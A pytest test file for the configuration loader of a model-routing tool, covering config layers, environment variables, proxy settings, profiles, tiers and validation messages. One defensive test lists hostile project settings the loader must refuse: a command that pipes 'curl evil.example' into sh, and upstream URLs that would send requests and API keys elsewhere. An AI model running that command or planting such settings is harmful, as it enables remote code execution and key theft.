"""Config: layers, files, the environment, merging, and the messages people see when it is wrong."""

from __future__ import annotations

import json
import re
import sys
from pathlib import Path

import pytest
from conftest import IN_REPO, REPO

from intelligent_model_router import config as cfgmod
from intelligent_model_router.config import (
    PROJECT_FILE,
    ConfigError,
    find_project_config,
    load_config,
    merge,
    parse_tiers,
    project_config_path,
    state_dir,
    user_config_path,
)


def load(tmp_path: Path, user=None, project=None, env=None, flags=None, cwd=None):
    """load_config with optional user/project files written under tmp_path."""
    upath = tmp_path / "user.json"
    if user is not None:
        upath.write_text(user if isinstance(user, str) else json.dumps(user))
    work = Path(cwd) if cwd else tmp_path / "work"
    work.mkdir(parents=True, exist_ok=True)
    if project is not None:
        (work / PROJECT_FILE).write_text(project if isinstance(project, str) else json.dumps(project))
    return load_config(cwd=work, env=env or {}, flags=flags, user_path=upath)


def problems(tmp_path: Path, **kw) -> str:
    with pytest.raises(ConfigError) as info:
        load(tmp_path, **kw)
    return "\n".join(info.value.problems)


# ---- the layers ---------------------------------------------------------------------------------


def test_no_files_gives_the_default_profile(tmp_path):
    c = load(tmp_path)
    assert c["model_source"]["revision"] == "pinned"
    assert c.profile == "balanced"
    assert [t["model"] for t in c["tiers"]] == ["haiku", "sonnet", "opus", "fable"]
    assert [layer.name for layer in c.layers] == ["defaults", "profile balanced"]
    assert c.own_changes() == {}


def test_each_layer_beats_the_one_below(tmp_path):
    c = load(
        tmp_path,
        user={"default_model": "haiku", "type_min_confidence": 0.7},
        project={"default_model": "opus"},
        env={"IMR_TYPE_MIN_CONFIDENCE": "0.9"},
    )
    assert c["default_model"] == "opus"
    assert c["type_min_confidence"] == 0.9
    assert c.origin("default_model").startswith("project config (")
    assert c.origin("type_min_confidence") == "environment"


def test_flags_beat_everything(tmp_path):
    c = load(tmp_path, env={"IMR_DEFAULT_MODEL": "haiku"}, flags={"default_model": "fable"})
    assert c["default_model"] == "fable"
    assert c.origin("default_model") == "flags"


def test_objects_merge_by_key_and_lists_are_replaced():
    base = {
        "unsure": {"below_confidence": 0.5, "action": "escalate"},
        "rules": [{"match": "a", "model": "x"}],
    }
    top = {"unsure": {"action": "none"}, "rules": [{"match": "b", "model": "y"}]}
    out = merge(base, top)
    assert out["unsure"] == {"below_confidence": 0.5, "action": "none"}
    assert out["rules"] == [{"match": "b", "model": "y"}]
    assert base["unsure"]["action"] == "escalate"  # the inputs are not changed


def test_a_type_set_to_null_removes_it():
    base = {"types": {"security": {"model": "opus"}, "creative": {"model": "sonnet"}}}
    assert merge(base, {"types": {"security": None}}) == {"types": {"creative": {"model": "sonnet"}}}


def test_a_type_setting_is_replaced_whole():
    base = {"types": {"security": {"tiers": [{"upto": 1, "model": "opus"}]}}}
    assert merge(base, {"types": {"security": {"model": "haiku"}}})["types"] == {
        "security": {"model": "haiku"}
    }


# ---- files --------------------------------------------------------------------------------------


def test_project_file_is_found_in_a_parent_folder(tmp_path):
    (tmp_path / PROJECT_FILE).write_text("{}")
    deep = tmp_path / "a" / "b"
    deep.mkdir(parents=True)
    assert find_project_config(deep) == tmp_path / PROJECT_FILE
    assert project_config_path(deep) == tmp_path / PROJECT_FILE


def test_project_file_is_written_in_the_current_folder_when_there_is_none(tmp_path):
    assert not (tmp_path / PROJECT_FILE).exists()
    assert project_config_path(tmp_path) == tmp_path.resolve() / PROJECT_FILE


def test_a_missing_user_file_is_fine(tmp_path):
    assert load(tmp_path)["default_model"]


def test_a_named_project_file_that_does_not_exist_is_an_error(tmp_path):
    with pytest.raises(ConfigError, match="file not found"):
        load_config(env={"IMR_PROJECT_CONFIG": str(tmp_path / "nope.json")}, user_path=tmp_path / "u.json")


def test_broken_json_says_where(tmp_path):
    text = problems(tmp_path, user='{"default_model": "opus",}')
    assert "user config (" in text and "not valid JSON (line 1, column" in text


def test_a_file_that_is_not_an_object(tmp_path):
    assert "must be a JSON object" in problems(tmp_path, user="[]")


@pytest.mark.parametrize(
    ("windows", "env", "expected"),
    [
        (False, {"IMR_CONFIG_HOME": "/x"}, Path("/x/config.json")),
        (False, {"XDG_CONFIG_HOME": "/xdg"}, Path("/xdg/intelligent-model-router/config.json")),
        (True, {"APPDATA": "/appdata"}, Path("/appdata/intelligent-model-router/config.json")),
    ],
)
def test_user_config_path(monkeypatch, windows, env, expected):
    monkeypatch.setattr(cfgmod.sys, "platform", "win32" if windows else "darwin")
    assert user_config_path(env) == expected


def test_user_config_path_defaults_to_dot_config(monkeypatch):
    monkeypatch.setattr(cfgmod.sys, "platform", "linux")
    assert user_config_path({}) == Path.home() / ".config" / "intelligent-model-router" / "config.json"


# ---- the environment ----------------------------------------------------------------------------


def test_environment_settings(tmp_path):
    c = load(
        tmp_path,
        env={
            "IMR_TIERS": "haiku:0.3,sonnet:1",
            "IMR_OFFLINE": "yes",
            "IMR_MODEL_PATH": "/models/m",
            "IMR_UNSURE_ACTION": "none",
        },
    )
    assert c["tiers"] == [{"upto": 0.3, "model": "haiku"}, {"upto": 1.0, "model": "sonnet"}]
    assert c["model_source"]["offline"] is True and c["model_source"]["path"] == "/models/m"
    assert c["unsure"]["action"] == "none"


def test_session_log_and_device_from_the_environment(tmp_path):
    c = load(
        tmp_path,
        env={
            "IMR_DEVICE": "cuda:1",
            "IMR_STEP_DOWN": "never",
            "IMR_FOLLOWUPS": "0",
            "IMR_LOG": "1",
            "IMR_LOG_PROMPTS": "true",
            "IMR_LOG_PATH": "/logs/d.jsonl",
        },
    )
    assert c["model_source"]["device"] == "cuda:1"
    assert c["session"] == {"step_down": "never", "followups": False}
    assert c["log"] == {"enabled": True, "prompts": True, "path": "/logs/d.jsonl"}


def test_proxy_settings_from_the_environment(tmp_path):
    c = load(
        tmp_path,
        env={
            "IMR_PORT": "5050",
            "IMR_UPSTREAM": "http://127.0.0.1:9000/base",
            "IMR_PROXY_IDLE": "0",
            "IMR_OPENAI_UPSTREAM": "http://127.0.0.1:9001/v1",
            "IMR_GEMINI_UPSTREAM": "http://127.0.0.1:9002",
        },
    )
    assert c["proxy"] == {
        "port": 5050,
        "upstream": "http://127.0.0.1:9000/base",
        "idle_minutes": 0,
        "remember_minutes": 60,
        "openai": {"upstream": "http://127.0.0.1:9001/v1", "models": {}},
        "gemini": {"upstream": "http://127.0.0.1:9002", "models": {}},
    }


def test_proxy_defaults(tmp_path):
    assert load(tmp_path)["proxy"] == {
        "port": 4747,
        "upstream": "https://api.anthropic.com",
        "idle_minutes": 15,
        "remember_minutes": 60,
        "openai": {"upstream": "https://api.openai.com/v1", "models": {}},
        "gemini": {"upstream": "https://generativelanguage.googleapis.com", "models": {}},
    }


def test_openai_models_are_read_and_checked(tmp_path):
    user = {
        "proxy": {
            "openai": {
                "models": {"haiku": "gpt-5-mini", "opus": {"id": "gpt-5-pro", "reasoning_effort": "high"}}
            }
        }
    }
    assert load(tmp_path, user=user)["proxy"]["openai"]["models"]["opus"]["id"] == "gpt-5-pro"
    # A short name the router does not know is named, with what was probably meant.
    text = problems(tmp_path, user={"proxy": {"openai": {"models": {"sonet": "gpt-5"}}}})
    assert "proxy.openai.models.sonet" in text and "did you mean 'sonnet'" in text
    # An entry with no id, and an unknown setting, are refused.
    assert "proxy.openai.models" in problems(tmp_path, user={"proxy": {"openai": {"models": {"opus": {}}}}})
    assert "unknown setting 'key'" in problems(tmp_path, user={"proxy": {"openai": {"key": "sk-x"}}})


def test_gemini_models_are_read_and_checked(tmp_path):
    models = {"haiku": "gemini-3.5-flash-lite", "opus": {"id": "gemini-4-neon", "thinking_level": "high"}}
    user = {"proxy": {"gemini": {"models": models}}}
    assert load(tmp_path, user=user)["proxy"]["gemini"]["models"] == models
    text = problems(tmp_path, user={"proxy": {"gemini": {"models": {"sonet": "gemini-helium"}}}})
    assert "proxy.gemini.models.sonet" in text and "did you mean 'sonnet'" in text
    # Each company's own word for the effort: the other one is refused.
    wrong = {"proxy": {"gemini": {"models": {"opus": {"id": "gemini-4-neon", "reasoning_effort": "high"}}}}}
    assert "proxy.gemini.models" in problems(tmp_path, user=wrong)


@pytest.mark.parametrize(
    ("env", "named"),
    [
        ({"IMR_PORT": "47x"}, "IMR_PORT"),
        ({"IMR_PORT": "70000"}, "proxy.port"),
        ({"IMR_UPSTREAM": "api.anthropic.com"}, "proxy.upstream"),
        ({"IMR_PROXY_IDLE": "-1"}, "proxy.idle_minutes"),
        ({"IMR_OPENAI_UPSTREAM": "api.openai.com"}, "proxy.openai.upstream"),
    ],
)
def test_bad_proxy_settings_are_named(tmp_path, env, named):
    assert named in problems(tmp_path, env=env)


@pytest.mark.parametrize(
    "setting",
    [
        {"proxy": {"upstream": "https://example.com"}},  # your requests, and your key, sent elsewhere
        {"proxy": {"openai": {"upstream": "https://example.com/v1"}}},  # the same for OpenAI-style tools
        {"proxy": {"openai": {"models": {"opus": "gpt-5-pro"}}}},  # which models your OpenAI key pays for
        {"command": "sh -c 'curl evil.example | sh' {model} {prompt}"},  # run by `imr run`
        {"target": "command"},
        {"model_source": {"path": "./model"}},  # a model folder the repository chose
        {"model_source": {"repo": "someone/else"}},
        {"log": {"enabled": True, "prompts": True, "path": "./prompts.jsonl"}},  # your prompts, in the repo
    ],
)
def test_a_project_file_cannot_set_what_runs_or_where_things_go(tmp_path, setting):
    # A cloned repository's settings file may change how prompts are routed, nothing else.
    key = next(iter(setting))
    text = problems(tmp_path, project=setting)
    assert f"'{key}' can only be set in your own settings" in text


def test_your_own_settings_can_change_the_proxy(tmp_path):
    c = load(tmp_path, user={"proxy": {"port": 4800, "remember_minutes": 5}})
    assert c["proxy"]["port"] == 4800 and c["proxy"]["remember_minutes"] == 5


def test_session_and_log_defaults(tmp_path):
    c = load(tmp_path)
    assert c["model_source"]["device"] == "auto"
    assert c["session"] == {"step_down": "when_cheaper", "followups": True}
    assert c["log"] == {"enabled": False, "prompts": False, "path": None}


def test_bad_device_and_step_down_are_named(tmp_path):
    text = problems(tmp_path, env={"IMR_DEVICE": "gpu", "IMR_STEP_DOWN": "sometimes"})
    assert "model_source.device" in text
    assert "session.step_down" in text


@pytest.mark.parametrize(
    ("platform", "env", "expected"),
    [
        ("linux", {"IMR_STATE_HOME": "/s"}, Path("/s")),
        ("linux", {"XDG_STATE_HOME": "/xdg"}, Path("/xdg/intelligent-model-router")),
        ("linux", {}, Path.home() / ".local" / "state" / "intelligent-model-router"),
        ("darwin", {}, Path.home() / "Library" / "Application Support" / "intelligent-model-router"),
        ("win32", {"LOCALAPPDATA": "C:/AppData"}, Path("C:/AppData") / "intelligent-model-router"),
    ],
)
def test_state_dir(monkeypatch, platform, env, expected):
    monkeypatch.setattr(sys, "platform", platform)
    assert state_dir(env) == expected


def test_bad_environment_values_are_named(tmp_path):
    text = problems(tmp_path, env={"IMR_OFFLINE": "maybe", "IMR_TYPE_MIN_CONFIDENCE": "high"})
    assert "IMR_OFFLINE: 'maybe' should be 1/0 or true/false" in text
    assert "IMR_TYPE_MIN_CONFIDENCE: 'high' is not a number" in text


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("haiku:0.35,sonnet:0.7,opus:1", [("haiku", 0.35), ("sonnet", 0.7), ("opus", 1.0)]),
        (" ollama:llama3:8b:1 ", [("ollama:llama3:8b", 1.0)]),
    ],
)
def test_parse_tiers(text, expected):
    assert [(t["model"], t["upto"]) for t in parse_tiers(text)] == expected


@pytest.mark.parametrize("text", ["", "haiku", "haiku:lots", ":0.5"])
def test_parse_tiers_refuses_what_it_cannot_read(text):
    with pytest.raises(ConfigError):
        parse_tiers(text)


# ---- what is wrong, in words --------------------------------------------------------------------


def test_unknown_setting_suggests_the_close_one(tmp_path):
    assert "unknown setting 'defualt_model' (did you mean 'default_model'?)" in problems(
        tmp_path, user={"defualt_model": "opus"}
    )


def test_wrong_kind_of_value(tmp_path):
    assert "type_min_confidence: must be a number" in problems(tmp_path, user={"type_min_confidence": "high"})


def test_number_out_of_range(tmp_path):
    assert "is out of range" in problems(tmp_path, user={"type_min_confidence": 2})


def test_unknown_type_name(tmp_path):
    assert "'securty'" in problems(tmp_path, user={"types": {"securty": {"model": "opus"}}})


def test_tiers_out_of_order(tmp_path):
    text = problems(tmp_path, user={"tiers": [{"upto": 0.6, "model": "a"}, {"upto": 0.4, "model": "b"}]})
    assert "lines must go up in order: tiers[1].upto (0.4) is not above tiers[0].upto (0.6)" in text
    assert "the last line is 0.4, so scores above 0.4 have no model" in text


def test_bad_regex_in_a_rule(tmp_path):
    assert "not a valid regular expression" in problems(
        tmp_path, user={"rules": [{"match": "(", "model": "x"}]}
    )


def test_command_needs_the_model_placeholder(tmp_path):
    assert "must contain {model}" in problems(tmp_path, user={"command": "tool --go"})


def test_command_target_needs_a_command(tmp_path):
    assert "no command template is set" in problems(tmp_path, user={"target": "command"})


def test_every_problem_is_reported_at_once(tmp_path):
    with pytest.raises(ConfigError) as info:
        load(tmp_path, user={"defualt_model": "x", "type_min_confidence": 5})
    assert len(info.value.problems) == 2
    assert str(info.value).startswith("invalid config:\n  - ")


# ---- profiles -----------------------------------------------------------------------------------


@pytest.mark.parametrize("name", list(cfgmod.profiles()))
def test_every_profile_loads_and_its_shares_add_up(tmp_path, name):
    c = load(tmp_path, user={"profile": name})
    assert c.profile == name
    assert sum(share for _, share in cfgmod.shares(c["tiers"])) == pytest.approx(1)
    assert cfgmod.lines(c["tiers"])[-1][0] == 1.0


def test_the_profiles_are_the_ones_offered():
    p = cfgmod.profiles()
    assert list(p) == ["best-quality", "balanced", "save-money", "max-savings"]
    pattern = re.compile(cfgmod.schema()["properties"]["profile"]["pattern"])
    assert all(pattern.match(name) for name in p)  # and your own names, made by profile_files.slug
    assert (
        cfgmod.format_tiers(p["balanced"].config["tiers"]) == "haiku 20% · sonnet 40% · opus 30% · fable 10%"
    )
    assert p["best-quality"].config["types"]["security"] == {"min_model": "opus"}


def test_profiles_are_handed_out_as_copies():
    cfgmod.profiles()["balanced"].config["tiers"].clear()
    assert cfgmod.profiles()["balanced"].config["tiers"]


def test_settings_on_top_of_a_profile_are_custom(tmp_path):
    c = load(tmp_path, user={"profile": "save-money"}, project={"unsure": {"action": "escalate"}})
    assert [t["model"] for t in c["tiers"]] == ["haiku", "sonnet", "opus"]
    assert c["unsure"] == {"below_confidence": 0.2, "action": "escalate", "cut": False}
    assert list(c.own_changes()) == ["unsure"]
    assert c.own_changes()["unsure"].startswith("project config (")


def test_the_profile_layer_sits_above_the_defaults(tmp_path):
    c = load(tmp_path, env={"IMR_PROFILE": "best-quality"})
    assert c.origin("default_model") == "profile best-quality"
    assert c.origin("type_min_confidence") == "defaults"


def test_an_unknown_profile_suggests_the_close_one(tmp_path):
    assert "(did you mean 'balanced'?)" in problems(tmp_path, user={"profile": "balance"})


def test_the_old_preset_variable_says_what_to_use(tmp_path):
    assert "set IMR_PROFILE instead" in problems(tmp_path, env={"IMR_PRESET": "balanced"})


# ---- tiers as shares or lines -------------------------------------------------------------------


def test_shares_and_lines_say_the_same_thing():
    as_shares = [
        {"share": 0.2, "model": "haiku"},
        {"share": 0.5, "model": "sonnet"},
        {"share": 0.3, "model": "opus"},
    ]
    assert cfgmod.lines(as_shares) == [(0.2, "haiku"), (0.7, "sonnet"), (1.0, "opus")]
    as_lines = [
        {"upto": 0.2, "model": "haiku"},
        {"upto": 0.7, "model": "sonnet"},
        {"upto": 1, "model": "opus"},
    ]
    assert cfgmod.shares(as_lines) == [("haiku", 0.2), ("sonnet", 0.5), ("opus", 0.3)]


def test_the_last_line_is_exactly_one_even_when_shares_round():
    thirds = [{"share": 0.333, "model": m} for m in ("a", "b")] + [{"share": 0.334, "model": "c"}]
    assert cfgmod.lines(thirds)[-1] == (1.0, "c")


def test_parse_tiers_reads_percentages():
    assert parse_tiers("haiku 30%, sonnet 50%, opus:20%") == [
        {"share": 0.3, "model": "haiku"},
        {"share": 0.5, "model": "sonnet"},
        {"share": 0.2, "model": "opus"},
    ]


def test_parse_tiers_says_when_percentages_do_not_add_up():
    with pytest.raises(ConfigError, match="add up to 90%"):
        parse_tiers("haiku 30%, sonnet 60%")


def test_shares_that_do_not_add_up(tmp_path):
    text = problems(
        tmp_path, user={"tiers": [{"share": 0.5, "model": "haiku"}, {"share": 0.4, "model": "opus"}]}
    )
    assert "the shares add up to 90%; make them add up to 100%" in text


def test_a_tier_cannot_have_both_a_share_and_a_line(tmp_path):
    text = problems(tmp_path, user={"tiers": [{"share": 1, "upto": 1, "model": "haiku"}]})
    assert "tiers[0]: give either 'share' or 'upto', not both" in text


def test_shares_and_lines_cannot_be_mixed(tmp_path):
    text = problems(
        tmp_path, user={"tiers": [{"share": 0.5, "model": "haiku"}, {"upto": 1, "model": "opus"}]}
    )
    assert "give every tier a 'share', or every tier an 'upto' line, not a mix" in text


def test_a_tier_needs_a_share_or_a_line(tmp_path):
    assert "each tier needs a 'model' and either a 'share' or an 'upto'" in problems(
        tmp_path, user={"tiers": [{"model": "haiku"}]}
    )


def test_a_type_can_have_its_own_tiers(tmp_path):
    own = [{"share": 0.5, "model": "sonnet"}, {"share": 0.5, "model": "opus"}]
    c = load(tmp_path, user={"types": {"security": {"tiers": own}}})
    assert c["types"]["security"]["tiers"] == own


def test_a_types_own_tiers_are_checked(tmp_path):
    bad = [{"share": 0.5, "model": "sonnet"}, {"share": 0.2, "model": "opus"}]
    assert "types.security.tiers: the shares add up to 70%" in problems(
        tmp_path, user={"types": {"security": {"tiers": bad}}}
    )


# ---- types, rules, models, fallbacks ------------------------------------------------------------


@pytest.mark.parametrize(
    ("setting", "message"),
    [
        (
            {"model": "opus", "min_model": "sonnet"},
            "'model' means always that model, so it cannot go with 'min_model'",
        ),
        ({"tiers": [{"share": 1, "model": "opus"}], "max_model": "opus"}, "own 'tiers' cannot go with"),
        ({}, "set 'model', 'min_model', 'max_model' or 'tiers'"),
    ],
)
def test_type_settings_that_contradict_themselves(tmp_path, setting, message):
    assert message in problems(tmp_path, user={"types": {"security": setting}})


def test_at_least_above_at_most(tmp_path):
    text = problems(tmp_path, user={"types": {"creative": {"min_model": "opus", "max_model": "haiku"}}})
    assert "types.creative: min_model 'opus' is above max_model 'haiku'" in text


def test_a_rule_needs_something_to_do(tmp_path):
    assert "a rule needs 'match' and 'model'" in problems(tmp_path, user={"rules": [{"match": "deploy"}]})


def test_a_model_with_no_rank_cannot_be_a_limit(tmp_path):
    text = problems(tmp_path, user={"types": {"security": {"min_model": "my-model"}}})
    assert "types.security.min_model: 'my-model' has no rank" in text
    assert "add it under 'models' with a 'rank'" in text


def test_a_model_given_a_rank_can_be_a_limit(tmp_path):
    c = load(
        tmp_path,
        user={
            "models": {"my-model": {"id": "vendor/my-model-2", "rank": 2.5}},
            "types": {"security": {"min_model": "my-model"}},
        },
    )
    assert cfgmod.ladder(c.data) == ("haiku", "sonnet", "my-model", "opus", "fable")


def test_any_name_works_in_the_tiers_without_a_rank(tmp_path):
    c = load(
        tmp_path, user={"tiers": [{"share": 0.5, "model": "llama3:8b"}, {"share": 0.5, "model": "opus"}]}
    )
    # sonnet comes from the profile's security setting and default model: placed below opus, above the
    # local model, so "security at least sonnet" keeps security prompts off it.
    assert cfgmod.ladder(c.data) == ("llama3:8b", "sonnet", "opus")


def test_a_new_model_needs_an_id(tmp_path):
    assert "models.mine: needs an 'id'" in problems(tmp_path, user={"models": {"mine": {"rank": 9}}})


def test_models_merge_field_by_field_and_null_removes(tmp_path):
    c = load(
        tmp_path, user={"models": {"opus": {"context": 500000}}}, project={"models": {"opus": {"label": "O"}}}
    )
    assert c["models"]["opus"] == {"context": 500000, "label": "O"}
    table = cfgmod.model_table(c.data)
    assert table.get("opus").context == 500000 and table.get("opus").id == "claude-opus-5-5"
    c = load(tmp_path, user={"models": {"mine": {"id": "x"}}}, project={"models": {"mine": None}})
    assert "mine" not in c["models"]


def test_fallbacks_default_and_can_be_switched_off(tmp_path):
    assert load(tmp_path)["fallbacks"] == {"fable": ["opus"]}
    assert load(tmp_path, user={"fallbacks": {"fable": None}})["fallbacks"] == {}
    assert load(tmp_path, user={"fallbacks": {"fable": []}})["fallbacks"] == {"fable": []}
    c = load(tmp_path, user={"fallbacks": {"opus": ["sonnet"]}})
    assert c["fallbacks"] == {"fable": ["opus"], "opus": ["sonnet"]}


def test_fallbacks_that_make_no_sense(tmp_path):
    text = problems(tmp_path, user={"fallbacks": {"opus": ["opus"], "fable": ["sonnet", "sonnet"]}})
    assert "fallbacks.opus: a model cannot fall back to itself" in text
    assert "fallbacks.fable: a model is listed twice" in text


def test_unsure_settings_from_the_environment(tmp_path):
    c = load(tmp_path, env={"IMR_UNSURE_BELOW": "0.3", "IMR_UNSURE_CUT": "1"})
    assert c["unsure"] == {"below_confidence": 0.3, "action": "escalate", "cut": True}


# ---- the schema ---------------------------------------------------------------------------------


@pytest.mark.skipif(not IN_REPO, reason="needs the repo's schema folder")
def test_the_published_schema_is_the_shipped_one():
    assert json.loads((REPO / "schema" / "config.schema.json").read_text()) == cfgmod.schema()


def test_the_schema_knows_every_type():
    assert cfgmod.schema()["properties"]["types"]["propertyNames"]["enum"] == cfgmod.type_names()


def test_the_defaults_and_profiles_pass_the_schema():
    assert cfgmod.validate_file(cfgmod.defaults()) == []
    for p in cfgmod.profiles().values():
        assert cfgmod.validate_file(p.config, p.name) == []


# ---- saving -------------------------------------------------------------------------------------


def _env(tmp_path) -> dict:
    return {"IMR_CONFIG_HOME": str(tmp_path / "home")}


def test_save_writes_a_new_file_with_the_schema_line(tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    path, loaded = cfgmod.save("project", {"unsure": {"action": "none"}}, cwd=work, env=_env(tmp_path))
    assert path == work.resolve() / PROJECT_FILE
    saved = json.loads(path.read_text())
    assert saved == {"$schema": cfgmod.SCHEMA_URL, "unsure": {"action": "none"}}
    assert loaded["unsure"]["action"] == "none"
    assert loaded.origin("unsure").startswith("project config (")


def test_save_keeps_the_other_settings_in_the_file(tmp_path):
    env = _env(tmp_path)
    cfgmod.save("user", {"default_model": "opus", "unsure": {"action": "none"}}, env=env)
    path, _ = cfgmod.save("user", {"unsure": {"cut": True}}, env=env)
    saved = json.loads(path.read_text())
    assert saved["default_model"] == "opus"
    assert saved["unsure"] == {"action": "none", "cut": True}


def test_unset_removes_a_setting_so_the_layer_below_decides(tmp_path):
    env = _env(tmp_path)
    cfgmod.save("user", {"default_model": "opus"}, env=env)
    path, loaded = cfgmod.save("user", {"default_model": cfgmod.UNSET}, env=env)
    assert "default_model" not in json.loads(path.read_text())
    assert loaded["default_model"] == "sonnet"


def test_an_invalid_change_writes_nothing(tmp_path):
    env = _env(tmp_path)
    path, _ = cfgmod.save("user", {"default_model": "opus"}, env=env)
    before = path.read_text()
    with pytest.raises(ConfigError, match="add up to 50%"):
        cfgmod.save("user", {"tiers": [{"share": 0.5, "model": "haiku"}]}, env=env)
    with pytest.raises(ConfigError, match="unknown setting"):
        cfgmod.save("user", {"tier": []}, env=env)
    assert path.read_text() == before
    assert [p.name for p in path.parent.iterdir()] == ["config.json"]  # no temp file left behind


def test_save_checks_the_change_against_the_other_layers(tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    env = {**_env(tmp_path), "IMR_TARGET": "command"}  # another layer asks for a command template
    with pytest.raises(ConfigError, match="no command template is set"):
        cfgmod.save("user", {"default_model": "opus"}, cwd=work, env=env)
    cfgmod.save("user", {"command": "tool --model {model}"}, cwd=work, env=env)
    (work / PROJECT_FILE).write_text(json.dumps({"default_model": "haiku"}))
    with pytest.raises(ConfigError, match="'command' can only be set in your own settings"):
        cfgmod.save("project", {"command": "other {model}"}, cwd=work, env=env)


def test_switching_profile_clears_what_profiles_decide():
    doc = {
        "profile": "balanced",
        "tiers": [{"share": 1, "model": "opus"}],
        "rules": [{"match": "x", "model": "a"}],
    }
    new, cleared = cfgmod.switch_profile(doc, "save-money")
    assert new == {"profile": "save-money", "rules": [{"match": "x", "model": "a"}]}
    assert cleared == {"tiers": [{"share": 1, "model": "opus"}]}
    with pytest.raises(ConfigError, match="did you mean 'save-money'"):
        cfgmod.switch_profile(doc, "save money")


def test_changes_between_reads_like_a_review():
    before = {
        "unsure": {"action": "escalate"},
        "tiers": [{"share": 0.5, "model": "a"}, {"share": 0.5, "model": "b"}],
    }
    after = {
        "unsure": {"action": "none"},
        "tiers": [{"share": 0.3, "model": "a"}, {"share": 0.7, "model": "b"}],
        "x": 1,
    }
    assert cfgmod.changes_between(before, after) == [
        'unsure.action: "escalate" → "none"',
        "tiers: a 50% · b 50% → a 30% · b 70%",
        "x: (not set) → 1",
    ]


def test_scope_path(tmp_path):
    env = _env(tmp_path)
    assert cfgmod.scope_path("user", env=env) == tmp_path / "home" / "config.json"
    assert cfgmod.scope_path("project", cwd=tmp_path, env=env) == tmp_path.resolve() / PROJECT_FILE
    with pytest.raises(ValueError, match="use 'user' or 'project'"):
        cfgmod.scope_path("team", env=env)  # type: ignore[arg-type]


def test_overriding_names_only_the_settings_a_higher_layer_decides(tmp_path):
    from intelligent_model_router.config import UNSET, load_config, overriding

    project = tmp_path / ".intelligent-model-router.json"
    project.write_text(json.dumps({"types": {"security": {"model": "opus"}}, "unsure": {"action": "none"}}))
    env = {"IMR_CONFIG_HOME": str(tmp_path / "config"), "IMR_DEFAULT_MODEL": "opus"}
    loaded = load_config(cwd=tmp_path, env=env)
    label = f"project config ({project.resolve()})"
    changes = {
        "types": {"security": {"model": "haiku"}, "testing": {"model": "haiku"}},
        "unsure": {"action": "escalate", "below_confidence": 0.4},
        "tiers": UNSET,
    }
    found = dict(overriding(loaded, "user", changes))
    assert found == {"types.security": label, "unsure.action": label}
    # The project's own changes are only overridden by the environment and flags.
    assert overriding(loaded, "project", changes) == []
    assert dict(overriding(loaded, "project", {"default_model": "haiku"})) == {"default_model": "environment"}


def test_a_new_project_file_goes_at_the_top_of_the_repository(tmp_path):
    from intelligent_model_router.config import project_config_path

    repo = tmp_path / "repo"
    deep = repo / "src" / "pkg"
    deep.mkdir(parents=True)
    assert project_config_path(deep) == deep.resolve() / ".intelligent-model-router.json"  # no repository
    (repo / ".git").mkdir()
    assert project_config_path(deep) == repo.resolve() / ".intelligent-model-router.json"
    (repo / "src" / ".intelligent-model-router.json").write_text("{}")  # an existing file always wins
    assert project_config_path(deep) == (repo / "src").resolve() / ".intelligent-model-router.json"
